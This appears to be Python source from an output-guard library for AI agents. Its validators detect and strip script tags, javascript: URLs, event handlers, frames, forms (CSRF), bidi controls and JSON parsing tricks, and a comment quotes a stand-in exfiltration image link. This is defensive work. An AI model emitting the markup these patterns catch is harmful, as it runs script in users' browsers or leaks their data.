        """``text`` with each span (sorted; overlapping ones merge) replaced by ``repl``."""
        parts: list[str] = []
        cursor = 0
        for start, end in spans:  # one join: no copy of the text per span
            if start >= cursor:
                parts += (text[cursor:start], repl)
            cursor = max(cursor, end)
        return "".join(parts) + text[cursor:]

    def search(self, text: str) -> bool:
        return any(self._spans(text[start:end]) for start, end in self._tags(text))

    def sub(self, repl: str, text: str) -> str:
        for p in self._PASSES:
            text = p.sub(lambda m: self._cut(m[0], self._spans(m[0]), repl), text)
        # The fourth pass's tags overlap: cut the union of their handlers at once.
        tags = [m.span(1) for m in self._AT_EVERY_LT.finditer(text)]
        spans = {(s + a, s + b) for s, e in tags for a, b in self._spans(text[s:e])}
        return self._cut(text, sorted(spans), repl)


# (pattern, label, also check after decoding character references)
_DANGEROUS = (
    (re.compile(r"<\s*script\b", re.IGNORECASE), "script tag", False),
    (_scheme("javascript"), "javascript: URL", True),
    (_scheme("vbscript"), "vbscript: URL", True),
    (_InTagEventHandler(), "inline event handler", False),
    (
        # Documents a browser runs script in: HTML, SVG and XML (incl. XHTML) data URLs.
        re.compile(
            r"\bdata\s*\\?:\s*(?:text\\?/html|image\\?/svg|(?:text|application)\\?/(?:[\w.+-]*\+)?xml)",
            re.IGNORECASE,
        ),
        "script-capable data: URL",
        True,
    ),
    (re.compile(r"<\s*(?:iframe|object|embed)\b", re.IGNORECASE), "embedded frame/object", False),
)


class _InTagFormAttribute(_InTagEventHandler):
    """``form=`` (an input or button outside any form joins one on the page by its id) and the
    ``formaction``/``formmethod``/... overrides, inside a tag, read as the event handlers are."""

    _HANDLER = re.compile(r"form(?:action|method|enctype|target)?", re.IGNORECASE)


# A tag is open when its name ends at whitespace, "/" or ">" (or the text ends): "<base-button>"
# and "<metadata>" are other elements. Checked outside code spans as well as fences: these names
# are common in prose about HTML and JSX ("wrap the inputs in a `<form>`").
_END = r"(?=[\t\n\f\r />]|$)"
_DANGEROUS_OUTSIDE_CODE = (
    (
        re.compile(r"<\s*(?:frame|frameset|applet|portal)" + _END, re.IGNORECASE),
        "embedded frame/object",
        False,
    ),
    # A form posts with the reader's cookies to the page's own origin (CSRF): one click on a
    # rendered "Confirm" button, or a button that joins a form already on the page.
    (re.compile(r"<form" + _END, re.IGNORECASE), "form (CSRF)", False),
    (_InTagFormAttribute(), "form (CSRF)", False),
    # <meta http-equiv=refresh> navigates with no click; <base href> re-points every relative
    # link and script the page loads after the answer.
    (re.compile(r"<(?:meta|base|link)" + _END, re.IGNORECASE), "meta/base/link tag", False),
)


def _blank_code_spans(text: str) -> str:
    """``text`` with inline code spans blanked (same length): a renderer shows them as text."""
    spans = _code_spans(text)
    if not spans:
        return text
    parts: list[str] = []
    cursor = 0
    for start, end in spans:
        parts += (text[cursor:start], " " * (end - start))
        cursor = end
    return "".join(parts) + text[cursor:]


# Policy names for DangerousContentValidator's action (gateway output.active_content, LiteLLM
# agentsec_active_content): what happens to script, frames, forms and similar markup in answers.
ACTIVE_CONTENT: dict[str, Action | None] = {
    "block": Action.BLOCK,
    "redact": Action.REDACT,
    "warn": Action.WARN,
    "off": None,
}

# "&" that starts a character reference (named, decimal or hex, ";" optional).
_CHAR_REF = re.compile(r"&(?=#?[A-Za-z0-9])")


class DangerousContentValidator:
    """Markup that turns into script execution if a downstream UI renders it as HTML."""

    name = "dangerous_content"

    def __init__(self, action: Action = Action.BLOCK) -> None:
        self.action = action

    # Browsers (and CommonMark link destinations) decode character references in URLs,
    # so href="&#106;avascript:..." runs script: URL schemes are also checked decoded.
    # Tags are not: "&lt;script&gt;" is displayed as text, never parsed as a tag.
    def check(self, text: str) -> list[Violation]:
        text = _outside_fences(text)  # code in a fenced block is shown, never rendered
        decoded = _unescape(text)
        prose = _blank_code_spans(text)
        found = [
            label
            for pattern, label, check_decoded in _DANGEROUS
            if pattern.search(text) or (check_decoded and pattern.search(decoded))
        ] + [label for pattern, label, _ in _DANGEROUS_OUTSIDE_CODE if pattern.search(prose)]
        return [
            Violation(self.name, f"{label} in output", self.action)
            for label in dict.fromkeys(found)
        ]

    def sanitize(self, text: str) -> str:
        for pattern, _, _ in (*_DANGEROUS, *_DANGEROUS_OUTSIDE_CODE):
            text = pattern.sub("[removed]", text)
        decoded = _unescape(text)
        if any(check and pattern.search(decoded) for pattern, _, check in _DANGEROUS):
            # A scheme hidden in character references: escape every reference's "&" so a
            # renderer shows it literally instead of decoding it. Never return decoded text:
            # "&amp;#106;" would become "&#106;", which decodes to script on the next pass.
            text = _CHAR_REF.sub("&amp;", text)
        return text


class MaxLengthValidator:
    name = "max_length"

    def __init__(self, max_chars: int, action: Action = Action.BLOCK) -> None:
        self.max_chars = max_chars
        self.action = action

    def check(self, text: str) -> list[Violation]:
        if len(text) > self.max_chars:
            return [Violation(self.name, f"output exceeds {self.max_chars} chars", self.action)]
        return []

    def sanitize(self, text: str) -> str:
        return text[: self.max_chars]


class BlockedPatternValidator:
    """Arbitrary regex deny-list."""

    name = "blocked_pattern"

    def __init__(self, patterns: Iterable[str], action: Action = Action.BLOCK) -> None:
        self._patterns = [re.compile(p, re.IGNORECASE) for p in patterns]
        self.action = action

    def check(self, text: str) -> list[Violation]:
        return [
            Violation(self.name, f"matched {p.pattern!r}", self.action)
            for p in self._patterns
            if p.search(text)
        ]

    def sanitize(self, text: str) -> str:
        for p in self._patterns:
            text = p.sub("[removed]", text)
        return text


def _not_json(constant: str) -> Any:
    raise ValueError(f"{constant} is not a JSON value")


def _finite_float(text: str) -> float:
    # "1e400" is valid JSON syntax but parses to inf, which then passes a schema with no
    # maximum and re-serialises as the non-JSON token Infinity.
    value = float(text)
    if not math.isfinite(value):
        raise ValueError("number out of range (parses to Infinity)")
    return value


def _unique_keys(pairs: list[tuple[str, Any]]) -> dict[str, Any]:
    # Parsers disagree on {"role": "user", "role": "admin"}: this one keeps the last, others
    # keep the first or reject it. A consumer could act on a value the schema never saw.
    doc: dict[str, Any] = {}
    for key, value in pairs:
        if key in doc:
            raise ValueError("duplicate key in an object")
        doc[key] = value
    return doc


unique_keys = _unique_keys


# Deeper documents are refused whatever the Python version: before 3.14 the json module
# raised RecursionError on deep nesting, 3.14 parses it, and the consumer's parser may not.
MAX_JSON_DEPTH = 256
MAX_JSON_CHARS = 1_000_000


def _too_deep(doc: Any, limit: int = MAX_JSON_DEPTH) -> bool:
    stack: list[tuple[Any, int]] = [(doc, 1)]
    while stack:
        value, depth = stack.pop()
        if isinstance(value, dict | list):
            if depth > limit:
                return True
            children = value.values() if isinstance(value, dict) else value
            stack.extend((child, depth + 1) for child in children)
    return False


class JsonSchemaValidator:
    """For agents whose output feeds a parser: require valid JSON matching a schema."""

    name = "json_schema"

    def __init__(
        self,
        schema: dict[str, Any],
        action: Action = Action.BLOCK,
        *,
        max_chars: int = MAX_JSON_CHARS,
    ) -> None:
        jsonschema.Draft202012Validator.check_schema(schema)
        self._validator = jsonschema.Draft202012Validator(schema)
        self.action = action
        self.max_chars = max_chars

    def check(self, text: str) -> list[Violation]:
        if len(text) > self.max_chars:
            # Parsing and validating is unbounded work on attacker-sized model output.
            return [Violation(self.name, f"output exceeds {self.max_chars} chars", self.action)]
        try:
            # NaN and Infinity are not JSON, and NaN passes every minimum and maximum.
            doc = json.loads(
                text,
                parse_constant=_not_json,
                parse_float=_finite_float,
                object_pairs_hook=_unique_keys,
            )
        except ValueError as exc:
            reason = getattr(exc, "msg", exc)
            return [Violation(self.name, f"output is not valid JSON: {reason}", self.action)]
        except RecursionError:
            # "[[[[...": deep nesting exhausts the stack. Report it; raising would crash the
            # caller's pipeline instead of withholding the output.
            return [
                Violation(self.name, "output is not valid JSON: nested too deeply", self.action)
            ]
        if _too_deep(doc):
            return [
                Violation(self.name, "output is not valid JSON: nested too deeply", self.action)
            ]
        try:
            errors = sorted(self._validator.iter_errors(doc), key=lambda e: list(e.path))
        except RecursionError:
            return [Violation(self.name, "output is nested too deeply to validate", self.action)]
        return [
            Violation(
                self.name,
                f"{'/'.join(str(p) for p in err.absolute_path) or '<root>'}: {err.message}",
                self.action,
            )
            for err in errors
        ]

    def sanitize(self, text: str) -> str:
        return text  # schema violations cannot be repaired by editing


# --------------------------------------------------------------------------- guard
# Explicit bidi formatting (embeddings, overrides, isolates and their closers) and the
# directional marks (LRM, RLM, ALM). Arabic and Hebrew letters carry their own direction
# and render without them; with them, text can show in an order it is not stored in.
# Their character references too: a client that renders HTML or markdown decodes them.
_BIDI_FORMAT = re.compile(
    "[\u061c\u200e\u200f\u202a-\u202e\u2066-\u2069]"
    r"|&#(?:x0*(?:61c|200[ef]|202[a-e]|206[6-9])(?![0-9a-f])|0*(?:1564|820[67]|823[4-8]|829[4-7])(?!\d));?"
    r"|&[lr]lm;",
    re.IGNORECASE,
)


# The same in HTML a client renders: <bdo>/<bdi>, dir= (and SVG direction= and
# unicode-bidi=) attributes, and the CSS direction and unicode-bidi properties.
_BIDI_HINT = re.compile(r"bd[io]|dir|bidi", re.IGNORECASE)
_BIDI_TAG = re.compile(r"</?bd[io](?=[\s/>])[^<>]*+>|<[a-z][\w:-]*+[^<>]*+>", re.IGNORECASE)
_BIDI_STYLE = re.compile(r"(?<=<style)[^<>]*+>([^<]*+(?:<(?!/style)[^<]*+)*+)", re.IGNORECASE)
_BIDI_ATTR = re.compile(
    r"(?<=[\s\"'/])(?:dir|direction|unicode-bidi)\s*+=\s*+(?:\"[^\"]*+\"|'[^']*+'|[^\s>]++)",
    re.IGNORECASE,
)
_BIDI_CSS = re.compile(r"(?:direction|unicode-bidi)\s*+:[^;\"'{}<>]*+;?", re.IGNORECASE)


def _bidi_markup_spans(text: str) -> list[tuple[int, int]]:
    """Where ``text`` sets direction in markup a client renders (not in fenced code or
    code spans, which show it as text)."""
    if "<" not in text or not _BIDI_HINT.search(text):
        return []
    view = _blank_code_spans(_outside_fences(text))
    if len(view) != len(text):
        view = text
    spans: list[tuple[int, int]] = []
    for tag in _BIDI_TAG.finditer(view):
        if tag[0][1:3].lower() in ("bd", "/b") and re.match(r"</?bd[io]", tag[0], re.I):
            spans.append(tag.span())
            continue
        for pattern in (_BIDI_ATTR, _BIDI_CSS):
            spans += [
                (tag.start() + m.start(), tag.start() + m.end()) for m in pattern.finditer(tag[0])
            ]
    for style in _BIDI_STYLE.finditer(view):
        spans += [
            (style.start(1) + m.start(), style.start(1) + m.end())
            for m in _BIDI_CSS.finditer(style[1])
        ]
    return spans


def _drop_spans(text: str, spans: list[tuple[int, int]]) -> str:
    parts, cursor = [], 0
    for start, end in sorted(spans):
        if start >= cursor:
            parts.append(text[cursor:start])
            cursor = end
        else:
            cursor = max(cursor, end)
    return "".join(parts) + text[cursor:]


class BidiControlValidator:
    """Removes bidi controls, so output shows in the order it is stored and checked: a
    key whose pieces an override, embedding or isolate swaps on screen (Trojan Source)
    reads as it is written. Direction set in HTML a client renders (``<bdo>``, ``dir=``,
    CSS ``direction``/``unicode-bidi``) is removed too; written with escapes it cannot
    remove (``direction&#58;rtl``, ``unicode-b\\69di``), the output is withheld. Part of
    :meth:`OutputGuard.default` unless ``keep_bidi_controls=True``."""

    name = "bidi_controls"

    def check(self, text: str) -> list[Violation]:
        n = len(_BIDI_FORMAT.findall(text)) + len(_bidi_markup_spans(text))
        if n:
            return [Violation(self.name, "bidi controls removed", Action.REDACT, {"count": n})]
        if "<" in text and _bidi_markup_spans(css_decoded(text)):
            return [Violation(self.name, "escaped bidi markup", Action.BLOCK)]
        return []

    def sanitize(self, text: str) -> str:
        text = _BIDI_FORMAT.sub("", text)
        return _drop_spans(text, _bidi_markup_spans(text))


class OutputGuard:
    """Runs validators in order and applies the strictest resulting action.

    ``BLOCK`` withholds the output and returns ``blocked_message``. ``REDACT``
    lets each validator rewrite the text; the rewritten text is then rechecked by every
    validator and withheld if any still objects. ``WARN`` only reports.

    ``report_only`` (profile ``monitor``): every validator runs on the text as given, every
    finding is reported as ``WARN`` with ``would_block`` in its detail when it would have
    blocked or redacted, and the text is never changed.
    """

    def __init__(
        self,
        validators: Sequence[OutputValidator],
        *,
        blocked_message: str = "[response withheld by output policy]",
        report_only: bool = False,
    ) -> None:
        self.validators = list(validators)
        self.blocked_message = blocked_message
        self.report_only = report_only

    @classmethod
    def default(
        cls,
        *,
        allowed_hosts: Sequence[str] = (),
        protected: Sequence[str] = (),
        dlp: DlpPolicy = DEFAULT_DLP,
        links_action: Action | None = None,
        active_content: Action | None = Action.BLOCK,
        keep_bidi_controls: bool = False,
        egress_allowlist: Sequence[str] | None | _FromProfile = FROM_PROFILE,
        report_only: bool | None = None,
        profile: str | None = None,
    ) -> OutputGuard:
        """Reasonable baseline: secrets and PII (under ``dlp``), exfil links, dangerous markup.

        ``active_content``: the action on script, frames, forms and other markup that runs or
        submits once rendered as HTML (:class:`DangerousContentValidator`); None turns it off,
        for clients that never render answers as HTML or markdown.

        ``keep_bidi_controls``: False (the default) removes explicit bidi controls and
        directional marks (U+061C, U+200E, U+200F, U+202A-U+202E, U+2066-U+2069) from the
        output (:class:`BidiControlValidator`); True keeps them, and the guard then reads
        the text as a bidi client shows it too.

        ``egress_allowlist``: when set, every URL must point at one of these domains
        (:class:`EgressAllowlistValidator`) in place of the markup-based link check;
        ``allowed_hosts`` and ``links_action`` are then not used.

        ``report_only``: see the class; for profile ``monitor``.

        ``profile`` (else ``$AGENTSEC_PROFILE``, else ``balanced``) supplies what is not passed:
        ``egress_allowlist`` from ``output.egress_allowlist`` (``[]`` under ``strict``: only
        ``allowed_hosts``; unset under ``balanced``), and ``report_only`` under ``monitor``."""
        if isinstance(egress_allowlist, _FromProfile):
            base: list[str] | None = profiles.value("output.egress_allowlist", profile)
            egress_allowlist = None if base is None else [*base, *allowed_hosts]
        if report_only is None:
            report_only = not profiles.enforcing(profile)
        validators: list[OutputValidator] = [] if keep_bidi_controls else [BidiControlValidator()]
        validators += [
            DlpValidator(dlp),
            EgressAllowlistValidator(egress_allowlist)
            if egress_allowlist is not None
            else ExfilLinkValidator(allowed_hosts, links_action=links_action),
        ]
        if active_content is not None:
            validators.append(DangerousContentValidator(active_content))
        if protected:
            validators.append(ProtectedStringValidator(protected))
        return cls(validators, report_only=report_only)

    def process(self, text: str) -> GuardResult:
        if getattr(_VARIANT_MEMO, "memo", None) is not None:  # a guard inside a guard's call
            return self._process(text)
        _VARIANT_MEMO.memo = {}
        try:
            return self._process(text)
        finally:
            _VARIANT_MEMO.memo = None

    def _process(self, text: str) -> GuardResult:
        if self.report_only:
            found = [x for v in self.validators for x in v.check(text)]
            return GuardResult(
                text,
                True,
                [
                    x
                    if x.action == Action.WARN
                    else dataclasses.replace(
                        x, action=Action.WARN, detail={**(x.detail or {}), "would_block": True}
                    )
                    for x in found
                ],
            )
        violations: list[Violation] = []
        current = text
        blocked = False
        # Truncation last, whatever the order given: a cut inside a secret leaves a value no
        # detector matches (35 of a key's 36 characters), so every detector reads it uncut.
        ordered = sorted(self.validators, key=lambda v: isinstance(v, MaxLengthValidator))
        for v in ordered:
            found = v.check(current)
            if not found:
                continue
            violations.extend(found)
            if any(x.action == Action.BLOCK for x in found):
                blocked = True
            elif any(x.action == Action.REDACT for x in found):
                current = v.sanitize(current)
                # Fail closed: if the validator still objects to its own sanitised output it
                # could not remove what it found, and "redacted" would be a lie.
                if any(x.action == Action.REDACT for x in v.check(current)):
                    violations.append(
                        Violation(
                            v.name, "could not be fully redacted; output withheld", Action.BLOCK
                        )
                    )
                    blocked = True
        if not blocked and current != text:
            # A later rewrite can build what an earlier validator would refuse ("!x(//evil)"
            # with x replaced by "[removed-external-url]" is an image), so recheck them all.
            # A redaction that only cuts the end (max_length after a longer placeholder) builds
            # nothing: it is applied and every validator rechecks the shorter text from the start.
            i = 0
            while i < len(ordered):
                v = ordered[i]
                i += 1
                found = [x for x in v.check(current) if x.action != Action.WARN]
                if not found:
                    continue
                if all(x.action == Action.REDACT for x in found):
                    cut = v.sanitize(current)
                    if len(cut) < len(current) and current.startswith(cut):
                        current, i = cut, 0
                        continue
                violations.append(
                    Violation(v.name, "redaction left content it refuses; output withheld",
                              Action.BLOCK)
                )  # fmt: skip
                blocked = True
                break
        if blocked:
            return GuardResult(self.blocked_message, False, violations)
        return GuardResult(current, True, violations)


def argument_text(raw: str, arguments: Any) -> str:
    """Tool-call arguments as a guard should read them: ``raw`` (the JSON text the client gets)
    plus every decoded string and key. JSON escaping turns a newline into ``\\n`` and other
    characters into ``\\uXXXX``, which hides a value from a guard that reads only the JSON."""
    parts: list[str] = [raw]
    stack: list[tuple[Any, int]] = [(arguments, 0), (raw, 0)]
    while stack:
        node, depth = stack.pop()
        if isinstance(node, str):
            if node is not raw:
                parts.append(node)
            # JSON in a string (a body or payload argument) is decoded by whoever gets it.
            if depth <= _ARG_JSON_DEPTH and (node is raw or node.lstrip()[:1] in ("{", "[")):
                try:
                    # Every pair, duplicates too: a dict keeps only the last, a client may
                    # keep the first.
                    stack.append((json.loads(node, object_pairs_hook=lambda p: p), depth + 1))
                except (ValueError, RecursionError):
                    pass  # not JSON: the string itself is still scanned
        elif isinstance(node, dict):
            parts.extend(str(k) for k in node)
            stack.extend((v, depth) for v in node.values())
        elif isinstance(node, list | tuple):
            stack.extend((v, depth) for v in node)
    return "\n".join(parts)


_ARG_JSON_DEPTH = 4  # JSON inside JSON strings, decoded this deep (as dlp.scan_args)
